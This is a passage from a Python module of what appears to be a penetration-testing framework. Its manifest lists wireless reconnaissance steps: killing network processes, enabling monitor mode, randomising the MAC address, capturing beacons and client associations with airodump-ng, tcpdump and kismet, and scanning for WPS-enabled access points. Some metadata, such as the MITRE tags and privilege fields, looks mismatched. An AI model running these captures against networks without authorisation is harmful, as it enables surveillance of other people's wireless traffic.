#!/usr/bin/env python3
import hashlib
import json
import os
import re
import shutil
import subprocess
import sys
import time
import urllib.parse

VERSION = "1.0.0"
PHASE = {"id": "wireless", "name": "Wireless", "order": 10}
RUNNER = "script"
BINARY = "phases/wireless/wireless.py"

MANIFEST = json.loads(r'''
{
  "schema": 1,
  "phase": {
    "id": "wireless",
    "name": "Wireless",
    "order": 10
  },
  "capabilities": [
    {
      "id": "wireless.interface-setup",
      "phase": "wireless",
      "label": "INTERFACE SETUP",
      "summary": "Prepare wireless interfaces for monitor mode and testing",
      "risk": "R2",
      "noise": "medium",
      "mitre": [
        "T1552.004"
      ],
      "platforms": [
        "linux"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 900,
      "opsec_safe": false,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "asset:ap"
      ],
      "inputs": [
        {
          "key": "iface",
          "type": "text",
          "required": false,
          "default": "wlan0"
        }
      ],
      "operations": [
        {
          "name": "Radio Unblock All",
          "label": "Radio Unblock All",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_interface_setup_radio_unblock_all_rfkill.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "rfkill",
          "args": [
            "unblock",
            "all"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Radio Status Check",
          "label": "Radio Status Check",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_interface_setup_radio_status_check_rfkill.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "rfkill",
          "args": [
            "list"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Link Status Pull",
          "label": "Link Status Pull",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_interface_setup_link_status_pull_ip.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "ip",
          "args": [
            "link",
            "show",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Link Down Before Mode",
          "label": "Link Down Before Mode",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_interface_setup_link_down_before_mode_ip.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "ip",
          "args": [
            "link",
            "set",
            "{iface}",
            "down"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Link Up After Mode",
          "label": "Link Up After Mode",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_interface_setup_link_up_after_mode_ip.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "ip",
          "args": [
            "link",
            "set",
            "{iface}",
            "up"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Kill Conflicting Processes",
          "label": "Kill Conflicting Processes",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_interface_setup_kill_conflicting_processes_airmon_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "airmon-ng",
          "args": [
            "check",
            "kill"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Monitor Mode Enable",
          "label": "Monitor Mode Enable",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_interface_setup_monitor_mode_enable_airmon_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "airmon-ng",
          "args": [
            "start",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Dev Mode Verify",
          "label": "Dev Mode Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_interface_setup_dev_mode_verify_iw.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "iw",
          "args": [
            "dev",
            "{iface}mon",
            "info"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Phy Capability Dump",
          "label": "Phy Capability Dump",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_interface_setup_phy_capability_dump_iw.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "iw",
          "args": [
            "phy",
            "info"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Regulatory Domain Get",
          "label": "Regulatory Domain Get",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_interface_setup_regulatory_domain_get_iw.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "iw",
          "args": [
            "reg",
            "get"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Regulatory Domain Set",
          "label": "Regulatory Domain Set",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_interface_setup_regulatory_domain_set_iw.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "iw",
          "args": [
            "reg",
            "set",
            "US"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Mac Randomize Monitor Iface",
          "label": "Mac Randomize Monitor Iface",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_interface_setup_mac_randomize_monitor_iface_macchanger.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "macchanger",
          "args": [
            "-r",
            "{iface}mon"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Mac Verify",
          "label": "Mac Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_interface_setup_mac_verify_macchanger.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "macchanger",
          "args": [
            "-s",
            "{iface}mon"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Channel Set Fixed",
          "label": "Channel Set Fixed",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_interface_setup_channel_set_fixed_iw.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "iw",
          "args": [
            "dev",
            "{iface}mon",
            "set",
            "channel",
            "6",
            "HT20"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Local Socket Baseline",
          "label": "Local Socket Baseline",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_interface_setup_local_socket_baseline_ss.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "ss",
          "args": [
            "-tlnp"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Iface State Artifact Verify",
          "label": "Iface State Artifact Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_interface_setup_iface_state_artifact_verify_file.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{artifacts}/iface_state.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Iface Snapshot Hash",
          "label": "Iface Snapshot Hash",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_interface_setup_iface_snapshot_hash_sha256sum.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{artifacts}/iface_state.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Interface Report Build",
          "label": "Interface Report Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_interface_setup_interface_report_build_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "iface_report.py",
            "--iface",
            "{iface}",
            "--out",
            "{artifacts}/iface_report.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        }
      ]
    },
    {
      "id": "wireless.monitor-capture",
      "phase": "wireless",
      "label": "MONITOR CAPTURE",
      "summary": "Broad spectrum beacon and client capture on monitor iface",
      "risk": "R2",
      "noise": "medium",
      "mitre": [
        "T1552.004"
      ],
      "platforms": [
        "linux"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 900,
      "opsec_safe": false,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "asset:ap"
      ],
      "inputs": [
        {
          "key": "iface",
          "type": "text",
          "required": false,
          "default": "wlan0mon"
        },
        {
          "key": "bssid",
          "type": "mac",
          "required": false
        }
      ],
      "operations": [
        {
          "name": "Band Scan 2G Capture",
          "label": "Band Scan 2G Capture",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_monitor_capture_band_scan_2g_capture_airodump_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "airodump-ng",
          "args": [
            "{iface}",
            "--band",
            "abg",
            "-w",
            "{artifacts}/cap/full_band",
            "--write-interval",
            "5"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Channel Hop OUI Collect",
          "label": "Channel Hop OUI Collect",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_monitor_capture_channel_hop_oui_collect_airodump_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "airodump-ng",
          "args": [
            "{iface}",
            "--write",
            "{artifacts}/cap/oui_scan",
            "--output-format",
            "csv,kismet,netxml"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Fixed Channel AP Focus",
          "label": "Fixed Channel AP Focus",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_monitor_capture_fixed_channel_ap_focus_airodump_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "airodump-ng",
          "args": [
            "{iface}",
            "-c",
            "6",
            "--bssid",
            "{bssid}",
            "-w",
            "{artifacts}/cap/ch6_focus"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Raw Beacon Dump",
          "label": "Raw Beacon Dump",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_monitor_capture_raw_beacon_dump_tcpdump.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "tcpdump",
          "args": [
            "-i",
            "{iface}",
            "-nn",
            "-w",
            "{artifacts}/cap/beacons.pcap",
            "-c",
            "5000",
            "type mgt subtype beacon"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Beacon Ssid Extract",
          "label": "Beacon Ssid Extract",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_monitor_capture_beacon_ssid_extract_tshark.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-r",
            "{artifacts}/cap/beacons.pcap",
            "-T",
            "fields",
            "-e",
            "wlan.ssid",
            "-e",
            "wlan.bssid",
            "-Y",
            "wlan.fc.type_subtype==8"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Client Assoc Extract",
          "label": "Client Assoc Extract",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_monitor_capture_client_assoc_extract_tshark.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-r",
            "{artifacts}/cap/full_band-01.cap",
            "-T",
            "fields",
            "-e",
            "wlan.sa",
            "-e",
            "wlan.da",
            "-Y",
            "wlan.fc.type_subtype==0"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Hidden Ssid Marker Hunt",
          "label": "Hidden Ssid Marker Hunt",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_monitor_capture_hidden_ssid_marker_hunt_grep.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-iE",
            "<length:\\\\s+0>|hidden",
            "{artifacts}/cap/oui_scan-01.csv"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Wps Ap Filter",
          "label": "Wps Ap Filter",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_monitor_capture_wps_ap_filter_grep.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-E",
            "WPS",
            "{artifacts}/cap/oui_scan-01.kismet.csv"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Ap Dedup Sort",
          "label": "Ap Dedup Sort",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_monitor_capture_ap_dedup_sort_sort.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "sort",
          "args": [
            "-u",
            "{artifacts}/cap/aps.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Ap Count Tally",
          "label": "Ap Count Tally",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_monitor_capture_ap_count_tally_wc.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "wc",
          "args": [
            "-l",
            "{artifacts}/cap/aps.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Kismet Headless Survey",
          "label": "Kismet Headless Survey",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_monitor_capture_kismet_headless_survey_kismet.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "kismet",
          "args": [
            "-c",
            "{iface}:name=tsmon",
            "--no-console-logging",
            "-n",
            "1"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Kismet Csv Parse",
          "label": "Kismet Csv Parse",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_monitor_capture_kismet_csv_parse_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "kismet_parse.py",
            "--in",
            "{artifacts}/cap/oui_scan-01.kismet.csv",
            "--out",
            "{artifacts}/cap/aps.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Capture Artifact Verify",
          "label": "Capture Artifact Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_monitor_capture_capture_artifact_verify_file.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{artifacts}/cap/full_band-01.cap"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Capture Hash Snapshot",
          "label": "Capture Hash Snapshot",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_monitor_capture_capture_hash_snapshot_sha256sum.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{artifacts}/cap/full_band-01.cap"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Capture Report Build",
          "label": "Capture Report Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_monitor_capture_capture_report_build_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "capture_report.py",
            "--in",
            "{artifacts}/cap/aps.json",
            "--out",
            "{artifacts}/cap_report.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Capture Integrity Check",
          "label": "Capture Integrity Check",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_monitor_capture_capture_integrity_check_aircrack_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "aircrack-ng",
          "args": [
            "--check",
            "{artifacts}/cap/ch6_focus-01.cap"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Airodump Csv Review",
          "label": "Airodump Csv Review",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_monitor_capture_airodump_csv_review_cat.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "{artifacts}/cap/oui_scan-01.csv"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        }
      ]
    },
    {
      "id": "wireless.ap-discovery",
      "phase": "wireless",
      "label": "AP DISCOVERY",
      "summary": "Enumerate access points, security modes and WPS availability",
      "risk": "R2",
      "noise": "medium",
      "mitre": [
        "T1552.004"
      ],
      "platforms": [
        "linux"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 900,
      "opsec_safe": false,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "asset:ap"
      ],
      "inputs": [
        {
          "key": "iface",
          "type": "text",
          "required": false,
          "default": "wlan0mon"
        }
      ],
      "operations": [
        {
          "name": "Encryption Filter Scan",
          "label": "Encryption Filter Scan",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_ap_discovery_encryption_filter_scan_airodump_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "airodump-ng",
          "args": [
            "{iface}",
            "--encrypt",
            "wpa,wpa2,wpa3",
            "--write",
            "{artifacts}/cap/enc_scan"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Opn Ap Sweep",
          "label": "Opn Ap Sweep",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_ap_discovery_opn_ap_sweep_airodump_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "airodump-ng",
          "args": [
            "{iface}",
            "--encrypt",
            "opn",
            "-w",
            "{artifacts}/cap/opn_scan"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Wps Enabled Ap Scan",
          "label": "Wps Enabled Ap Scan",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_ap_discovery_wps_enabled_ap_scan_wash.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "wash",
          "args": [
            "-i",
            "{iface}",
            "-C"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Iw Managed Scan",
          "label": "Iw Managed Scan",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_ap_discovery_iw_managed_scan_iw.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "iw",
          "args": [
            "dev",
            "wlan0",
            "scan",
            "flush",
            "freq",
            "2412",
            "2437",
            "2462"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Nmcli Wifi Rescan",
          "label": "Nmcli Wifi Rescan",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_ap_discovery_nmcli_wifi_rescan_nmcli.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "nmcli",
          "args": [
            "device",
            "wifi",
            "rescan",
            "ifname",
            "wlan0"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Nmcli Wifi List Full",
          "label": "Nmcli Wifi List Full",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_ap_discovery_nmcli_wifi_list_full_nmcli.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            }
          ],
          "runner": "script",
          "binary": "nmcli",
          "args": [
            "-f",
            "SSID,BSSID,CHAN,FREQ,SECURITY,SIGNAL",
            "device",
            "wifi",
            "list",
            "ifname",
            "wlan0"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
